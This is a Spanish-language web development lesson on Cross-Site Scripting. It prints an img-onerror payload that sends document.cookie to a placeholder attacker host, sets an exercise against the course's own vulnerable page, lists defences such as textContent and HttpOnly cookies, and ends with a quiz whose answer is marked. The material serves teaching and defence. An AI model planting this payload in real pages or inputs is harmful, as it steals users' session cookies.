# JavaScript
## Vulnerabilidades

### <abbr title="Cross-Site Scripting">XSS</abbr>

Ocurre cuando un usuario malicioso introduce en un campo código susceptible de ser interpretado por el navegador (HTML y/o JavaScript) de otros usuarios[^1].

El código más sencillo capaz de explotar la vulnerabilidad es:
```html
<img src='no' onerror="this.src='https://malo.web/robo?cookie=' + document.cookie;this.onerror=null;">
```

> **❓ Ejercicio:** _Introduce el código anterior en la [web vulnerable del tema de HTML](../../tema3/html/vulnerabilidades.html). Utilizando el inspector del navegador, averigua cómo se envían las cookies al atacante y piensa cómo arreglarías los problemas de dicha web._
> <details><summary><em>Diagrama solución...</em></summary><br>
> <object type="image/svg+xml" data="./files/xss.excalidraw.svg" width="100%"></object>
> </details>
> <br>

Para prevenir el XSS:
1. Usar [`textContent`](../../tema5/js/apis-dom-creacion.html#innerHTML) para escapar el contenido introducido por los usuarios antes de mostrarlo.
1. No utilizar el [`eval`](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/eval) de JavaScript.
1. Configurar las cookies de sesión para que sean [`HttpOnly`](../../tema2/http/cookies.html#httponly), de modo que no estarán presentes en el `document.cookie`.
1. Nunca guardar credenciales en el [Web Storage](../../tema5/js/apis-almacenamiento-webstorage.html).

> **🧠 Autoevaluación:** ¿Cuál de estas formas de mostrar un comentario escrito por un usuario es segura frente a XSS?
> - [ ] `element.innerHTML = comment`
> - [x] `element.textContent = comment`
> - [ ] `document.write(comment)`

[^1]: Cuando el código inyectado lo interpreta el servidor, por ejemplo como SQL, la vulnerabilidad es otra: [SQL Injection](../../tema8/persistencia/vulnerabilidades.html), que ya viste en el tema de Persistencia.
